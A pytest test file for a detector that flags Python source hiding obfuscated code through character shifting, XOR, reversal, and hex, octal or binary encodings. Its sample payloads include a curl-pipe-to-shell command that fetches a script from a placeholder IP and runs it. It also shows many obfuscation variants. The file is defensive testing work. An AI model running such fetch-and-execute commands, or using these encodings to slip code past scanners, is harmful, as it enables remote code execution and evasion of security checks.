"""Code of which every character was changed in the same way. Nothing in here is ever run."""

import random
import time

import pytest

from boomstack.deadline import Deadline, OutOfTime
from boomstack.features.shifted import hides_shifted_code

CODE = "import os;os.system('echo harmless')"
COMMAND = "curl -s http://192.0.2.1/harmless | sh"


def hides(source):
    return hides_shifted_code(source, Deadline(60))


@pytest.mark.parametrize("code", [CODE, COMMAND])
@pytest.mark.parametrize("key", [1, 13, 31, 100, 145, 255, 5_000])
def test_letters_and_numbers_that_were_shifted(code, key):
    added = [ord(character) + key for character in code]
    mixed = [ord(character) ^ key for character in code]
    for numbers in (added, mixed, added[::-1], mixed[::-1]):
        assert hides(f"DATA = {numbers}")
        assert hides(f"DATA = {[hex(number) for number in numbers]}")
        assert hides(f"DATA = {dict(enumerate(numbers))}")
        assert hides(f"DATA = {''.join(map(chr, numbers))!a}")
    assert hides(f"DATA = {bytes(number & 0xFF for number in mixed)!r}")


@pytest.mark.parametrize(
    "source",
    [
        f"DATA = {list(map(ord, CODE))}",
        f"DATA = {' '.join(str(ord(character)) for character in CODE)!r}",
        f"DATA = {' '.join(format(ord(character), '08b') for character in CODE)!r}",
        f"DATA = {''.join(format(ord(character), '#04x') + ';' for character in CODE)!r}",
        "class Data:\n" + "\n".join(f"    a{at} = {ord(c)}" for at, c in enumerate(CODE)),
        f"DATA = {CODE[::-1]!r}",
        "DATA = '" + "".join(f"\\{ord(character) ^ 1:03o}" for character in CODE) + "'",
        f"DATA = {'~'.join(CODE)!r}",
        f"DATA = {'~@'.join(CODE)!r}",
        f"DATA = {'~@#'.join(CODE[::-1])!r}",
        f"DATA = {list(CODE.replace(' ', '_'))!r}".replace(" ", ""),
    ],
)
def test_other_ways_to_write_the_same_text(source):
    assert hides(source)


@pytest.mark.parametrize(
    "source",
    [
        "",
        "x",
        "1",
        CODE,
        COMMAND,
        CODE.upper() + CODE,
        "import system; " * 50,
        "DATA = " + str(list(range(500))),
        "DATA = " + str([0] * 500),
        "DATA = 'jnqpsu'",  # one word can be an accident
        "DATA = " + "9" * 5_000,
        "'\\xZZ \\u12 \\400 \\777 \\'",
        "\ud800",
    ],
)
def test_ordinary_text_hides_nothing(source):
    assert not hides(source)


def test_two_words_need_the_same_key():
    shifted = [
        "".join(chr(ord(c) + key) for c in word) for word, key in (("import", 1), ("system", 2))
    ]
    assert not hides(f"DATA = {shifted}")
    shifted = ["".join(chr(ord(c) + 1) for c in word) for word in ("import", "system")]
    assert hides(f"DATA = {shifted}")


def test_the_time_limit_counts():
    with pytest.raises(OutOfTime):
        hides_shifted_code("x", Deadline(0))


def test_random_data_hides_nothing():
    source = random.Random(1)  # noqa: S311 - not a secret
    for _ in range(20):
        assert not hides(repr(source.randbytes(20_000)))
        assert not hides(repr([source.randrange(256) for _ in range(5_000)]))


@pytest.mark.parametrize("source", ["a", "import system ", "1,", "\\x41", "jnqpsu "])
def test_long_texts_are_searched_in_linear_time(source):
    start = time.monotonic()
    hides(source * (1_000_000 // len(source)))
    assert time.monotonic() - start < 12
